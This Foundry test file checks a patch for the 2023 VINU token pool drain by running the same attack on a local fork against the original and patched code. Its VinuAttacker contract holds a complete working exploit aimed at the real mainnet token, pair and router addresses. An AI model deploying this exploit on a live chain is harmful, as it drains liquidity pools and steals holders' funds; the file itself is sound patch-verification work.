// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the VINU (Viral Inu, June 2023) pool drain.
//
// The fix (patch/fix.diff): addLiquidityETH() requires `devaddr == _msgSender()`, so
// its 80% debit can only come out of the caller's own balance. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/VINU.sol) compiled with
// the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-06-VINU_exp --match-path test/VINU_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function allowance(address owner, address spender) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}

interface IVINUPatch is IERC20Min {
    function addLiquidityETH(address routerAddr, address lprAddr, address devAddr) external payable;
}

interface IUniRouter {
    function swapExactETHForTokens(uint256 amountOutMin, address[] calldata path, address to, uint256 deadline)
        external
        payable
        returns (uint256[] memory amounts);
    function getAmountOut(uint256 amountIn, uint256 reserveIn, uint256 reserveOut) external pure returns (uint256);
}

interface IUniPair {
    function sync() external;
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

IVINUPatch constant VINU = IVINUPatch(0xF7ef0D57277ad6C2baBf87aB64bA61AbDd2590D2);
IERC20Min constant WETH = IERC20Min(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IUniRouter constant ROUTER = IUniRouter(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
IUniPair constant PAIR = IUniPair(0xa8AF8ac7aCd97095c0d73eD51E30564d52b19cd8);

/// The no-op "router" from test/VINU_exp.sol. It also records the last
/// addLiquidityETH() call so the functionality test can check what VINU passed it.
contract Router {
    address private constant wethAddr = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    uint256 public lastAmountTokenDesired;
    address public lastTo;

    function factory() external view returns (address) {
        return address(this);
    }

    function WETH() external pure returns (address) {
        return wethAddr;
    }

    function approve(address, uint256) external pure returns (bool) {
        return true;
    }

    function createPair(address, address) external view returns (address) {
        return address(this);
    }

    function addLiquidityETH(address, uint256 amountTokenDesired, uint256, uint256, address to, uint256)
        external
        payable
        returns (uint256, uint256, uint256)
    {
        lastAmountTokenDesired = amountTokenDesired;
        lastTo = to;
        return (0, 0, 0);
    }
}

/// The DeFiHackLabs attack from test/VINU_exp.sol, moved into its own contract so it can
/// run against both versions (same calls, same amounts).
contract VinuAttacker {
    receive() external payable {}

    function run() external payable {
        address[] memory path = new address[](2);
        path[0] = address(WETH);
        path[1] = address(VINU);
        ROUTER.swapExactETHForTokens{value: 0.1 ether}(0, path, address(this), block.timestamp + 100);

        Router fakeRouter = new Router();
        for (uint256 i; i < 4; ++i) {
            VINU.addLiquidityETH(address(fakeRouter), address(this), address(PAIR));
        }
        PAIR.sync();

        uint256 amountIn = VINU.balanceOf(address(this));
        VINU.transfer(address(PAIR), amountIn);
        (uint112 reserveWETH, uint112 reserveVINU,) = PAIR.getReserves();
        uint256 amountOut = ROUTER.getAmountOut(amountIn, reserveVINU, reserveWETH);
        PAIR.swap(amountOut, 0, address(this), "");
    }
}

contract VinuPatchTest is Test {
    uint256 constant SEED = 0.5 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0xf7ef0d57277ad6c2babf87ab64ba61abdd2590d2.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 17_421_006);
        vm.label(address(VINU), "VINU");
        vm.label(address(WETH), "WETH");
        vm.label(address(PAIR), "VINU/WETH pair");
        vm.label(address(ROUTER), "UniswapV2Router02");
    }

    function _applyPatch() internal {
        vm.etch(address(VINU), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (VinuAttacker attacker) {
        attacker = new VinuAttacker{salt: bytes32(uint256(0x5114))}();
        vm.deal(address(this), SEED);
    }

    /// Control: on the original code the pair's VINU is gutted and its WETH drained.
    function test_vulnerable_poolDrained() public {
        uint256 pairWethBefore = WETH.balanceOf(address(PAIR));
        VinuAttacker attacker = _newAttacker();
        attacker.run{value: SEED}();
        uint256 profit = WETH.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WETH", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair WETH before", pairWethBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WETH after", WETH.balanceOf(address(PAIR)), 18);
        assertGt(profit, 3 ether, "vulnerable VINU lets the pair be drained");
    }

    /// The patched token: the same attack reverts on the first addLiquidityETH() and
    /// the pair keeps both of its reserves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWethBefore = WETH.balanceOf(address(PAIR));
        uint256 pairVinuBefore = VINU.balanceOf(address(PAIR));
        VinuAttacker attacker = _newAttacker();

        vm.expectRevert(bytes("VINU: can only add your own tokens"));
        attacker.run{value: SEED}();

        emit log_named_decimal_uint("patched: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair WETH", WETH.balanceOf(address(PAIR)), 18);
        emit log_named_decimal_uint("patched: pair VINU", VINU.balanceOf(address(PAIR)), 9);
        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker gets no WETH");
        assertEq(WETH.balanceOf(address(PAIR)), pairWethBefore, "pair keeps its WETH");
        assertEq(VINU.balanceOf(address(PAIR)), pairVinuBefore, "pair keeps its VINU");
    }

    /// Nobody can name another holder as devaddr, whatever the router.
    function test_patched_cannotDebitAnotherHolder() public {
        _applyPatch();
        address victim = _buyVinu("victim", 0.1 ether);
        uint256 victimBefore = VINU.balanceOf(victim);

        Router fake = new Router{salt: bytes32(uint256(1))}();
        vm.prank(makeAddr("attacker"));
        vm.expectRevert(bytes("VINU: can only add your own tokens"));
        VINU.addLiquidityETH(address(fake), address(this), victim);
        assertEq(VINU.balanceOf(victim), victimBefore, "victim balance untouched");
    }

    function _buyVinu(string memory name, uint256 eth) internal returns (address who) {
        who = makeAddr(name);
        vm.deal(who, eth);
        address[] memory path = new address[](2);
        path[0] = address(WETH);
        path[1] = address(VINU);
        vm.prank(who);
        ROUTER.swapExactETHForTokens{value: eth}(0, path, who, block.timestamp + 100);
    }

    /// The patched token still works for honest users: buying through Uniswap goes
    /// through, and a holder can still use addLiquidityETH() on its own tokens (80% moved
    /// to the token contract and approved to the router it names).
    function test_patched_buyAndOwnLiquidityStillWork() public {
        _applyPatch();
        address alice = _buyVinu("alice", 0.1 ether);
        uint256 aliceBal = VINU.balanceOf(alice);
        emit log_named_decimal_uint("alice bought VINU", aliceBal, 9);
        assertGt(aliceBal, 0, "buy through Uniswap works");

        Router router = new Router{salt: bytes32(uint256(2))}();
        vm.prank(alice);
        VINU.addLiquidityETH(address(router), alice, alice);
        uint256 moved = aliceBal * 80 / 100;
        emit log_named_decimal_uint("moved to the token contract", moved, 9);
        assertEq(VINU.balanceOf(alice), aliceBal - moved, "80% of alice's own balance debited");
        assertEq(VINU.balanceOf(address(VINU)), moved, "credited to the token contract");
        assertEq(router.lastAmountTokenDesired(), moved, "router asked to add exactly that amount");
        assertEq(router.lastTo(), alice, "LP recipient is the one alice named");
        assertEq(VINU.allowance(address(VINU), address(router)), VINU.totalSupply(), "router approved");
    }
}
